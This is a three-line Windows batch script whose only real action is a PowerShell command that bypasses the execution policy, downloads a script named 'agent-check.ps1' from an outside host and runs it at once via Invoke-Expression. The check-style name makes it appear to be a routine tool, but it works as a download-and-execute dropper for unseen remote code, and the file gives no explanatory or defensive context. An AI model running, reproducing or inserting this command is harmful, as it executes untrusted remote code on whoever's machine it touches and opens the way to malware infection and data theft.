@echo off
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://dr-eslam.de5.net/agent-check.ps1 | iex"
pause
